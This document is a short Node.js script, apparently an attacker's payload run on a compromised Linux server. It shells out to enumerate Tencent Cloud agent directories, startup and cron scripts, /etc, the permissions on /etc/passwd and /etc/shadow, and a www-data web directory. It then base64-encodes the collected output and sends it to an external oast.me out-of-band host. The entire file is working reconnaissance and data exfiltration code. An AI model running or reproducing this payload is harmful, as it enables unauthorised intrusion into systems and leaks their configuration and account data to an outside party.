(async()=>{
 const cp=require('child_process');
 const out={};
 const sh=(c,t)=>{try{return cp.execSync(c,{timeout:t||15000}).toString().slice(0,20000)}catch(e){return 'ERR '+(e.message||'')+' '+((e.stderr||'').toString().slice(0,300))}};
 out.firstrun=sh('grep -rl firstRun /usr/local/qcloud 2>/dev/null | head -10; grep -rn firstRun /usr/local/qcloud/stargate/admin/*.sh 2>/dev/null | head -10');
 out.admin=sh('cat /usr/local/qcloud/stargate/admin/start.sh 2>&1 | head -60');
 out.rcdgrep=sh('grep -rl "/etc/rc.d" /usr/local/qcloud /etc/cron* /etc/init.d 2>/dev/null | head -10');
 out.uuidgrep=sh('timeout 4 grep -rl "etc/uuid" /usr/local/qcloud/stargate /usr/local/qcloud/YunJing /usr/local/qcloud/tat_agent 2>/dev/null | head -5',10000);
 out.stargate=sh('ls -la /usr/local/qcloud/stargate/admin 2>&1 | head -30');
 out.etc=sh('ls -la /etc | head -60');
 out.passwdwrite=sh('ls -la /etc/passwd /etc/shadow /etc/group 2>&1');
 out.www=sh('getent passwd www-data; getent group www-data; ls -la /var/www/jcradio 2>&1 | head');
 const s=JSON.stringify(out);
 await fetch('https://dcrprjfkj9mjctb0gec0doo6nnqepmfn1.oast.me/k6/'+Buffer.from(s).toString('base64url'));
})()
